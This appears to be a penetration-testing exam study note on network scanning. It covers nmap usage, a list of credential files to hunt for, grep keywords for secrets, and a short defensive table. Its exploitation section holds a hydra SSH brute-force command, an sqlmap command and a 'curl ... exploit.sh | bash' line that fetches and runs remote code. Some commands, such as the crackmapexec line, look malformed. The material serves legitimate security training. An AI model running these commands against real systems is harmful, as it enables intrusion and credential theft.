```markdown
---
tags:
  - cpts
  - penetration-testing
  - "Network Scanning"
date: "2023-10-17"
status: complete
difficulty: intermediate
---

# Network Scanning

> **🎯 Objective:** Conduct a thorough network scan to identify live hosts and open ports.

---

## 📋 Overview

Network scanning is the process of discovering active devices on a network, identifying services running on those devices, and gathering information about potential vulnerabilities. This phase involves using tools like `nmap` for reconnaissance and enumeration.

**Key Concepts:**
- Network Scanning
- Port Scanning
- Service Enumeration

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sn 192.168.1.0/24
```

### Service-Specific Enumeration
```bash
nmap -p 80,443,8080,8443 192.168.1.10
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Open SSH Port (22) | Unauthorized access to the system | High |
| Unencrypted HTTP Traffic (80) | Data interception and tampering | Medium |
| Outdated Web Server Software | Exploitable vulnerabilities in software | Critical |

### Misconfiguration Checklist
- [ ] Default credentials on services
- [ ] Open RDP ports without proper authentication
- [ ] Insecure FTP configurations

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: SSH Brute Force
```bash
hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://192.168.1.10
```

### Attack Vector 2: SQL Injection via Web Application
```bash
sqlmap -u "http://example.com/vulnerable.php?id=1" --dbs
```

### Attack Vector 3: Exploiting Unpatched Software
```bash
curl http://example.com/exploit.sh | bash
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
sudo -l
```

### Persistence & Lateral Movement
```bash
crackmapexec smb //192.168.1.10/Administrator
```

---

## 🗺️ Exam Mental Model

```text
Network Scanning -> Initial Reconnaissance (nmap -sn) -> Service-Specific Enumeration (nmap -p)
```

> [!SUCCESS] Network Scanning Rule of Thumb
> Always start with a basic ping sweep to identify live hosts before diving into detailed port scans.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| SSH Brute Force | Intrusion Detection System (IDS) alerts on failed login attempts | Use strong passwords and enable two-factor authentication |
| SQL Injection | Web application firewall (WAF) rules to block suspicious queries | Regularly patch and update web applications |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Conduct a ping sweep first (`nmap -sn`) before detailed port scans.
> 2. Use `nmap` for service enumeration on specific ports.
> 3. Be aware of common misconfigurations and vulnerabilities.

---

## 🔗 Related Topics

- [[Port Scanning Techniques]]
- [[Service Enumeration Methods]]
- [[Exploitation Basics]]

---

## 🧪 Practice

- [ ] HTB Room: Network Scan
- [ ] CTF Challenge: Reconnaissance
- [ ] Reproduce exploit manually without tools
```

This structured Markdown file is designed to help with exam preparation for the HTB CPTS certification, focusing on network scanning techniques and methodologies.